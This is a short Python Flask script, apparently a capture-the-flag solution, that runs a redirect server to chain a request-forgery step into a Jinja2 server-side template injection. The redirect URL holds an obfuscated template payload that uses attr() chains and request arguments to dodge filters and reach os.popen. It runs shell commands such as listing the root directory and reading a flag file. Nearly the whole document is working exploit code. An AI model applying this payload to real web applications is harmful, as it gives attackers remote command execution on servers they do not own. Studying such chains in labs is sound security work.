from flask import Flask, Response, request, redirect
app = Flask(__name__)

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def catch(path):
    if request.method == 'HEAD':
        resp = Response("")
        resp.headers['Content-Type'] = 'text/x-component'
        return resp
    #return redirect('http://0.0.0.0:3000/register?username=testUser&password=testUser')
    
    #url = """http://0.0.0.0:3000/home?token=fa3117ef631e0398f611bf01b7d391db&directory={%with output=((((request|attr('application'))|attr(request|attr("args")|attr("get")('globals')))|attr(request|attr("args")|attr("get")('getitem')))(request|attr("args")|attr("get")('builtins'))|attr(request|attr("args")|attr("get")('getitem')))(request|attr("args")|attr("get")('import'))('os')|attr('popen')(request|attr("args")|attr("get")('cmd'))|attr('read')()%}{%print(output)%}{%endwith%}&globals=__globals__&getitem=__getitem__&builtins=__builtins__&import=__import__&cmd=ls -lah /"""
    
    url = """http://0.0.0.0:3000/home?token=fa3117ef631e0398f611bf01b7d391db&directory={%with output=((((request|attr('application'))|attr(request|attr("args")|attr("get")('globals')))|attr(request|attr("args")|attr("get")('getitem')))(request|attr("args")|attr("get")('builtins'))|attr(request|attr("args")|attr("get")('getitem')))(request|attr("args")|attr("get")('import'))('os')|attr('popen')(request|attr("args")|attr("get")('cmd'))|attr('read')()%}{%print(output)%}{%endwith%}&globals=__globals__&getitem=__getitem__&builtins=__builtins__&import=__import__&cmd=cat /flagd831a1d93a.txt"""
    
    return redirect(url)


app.run(host="0.0.0.0", port=8001, threaded=True, debug=False)

        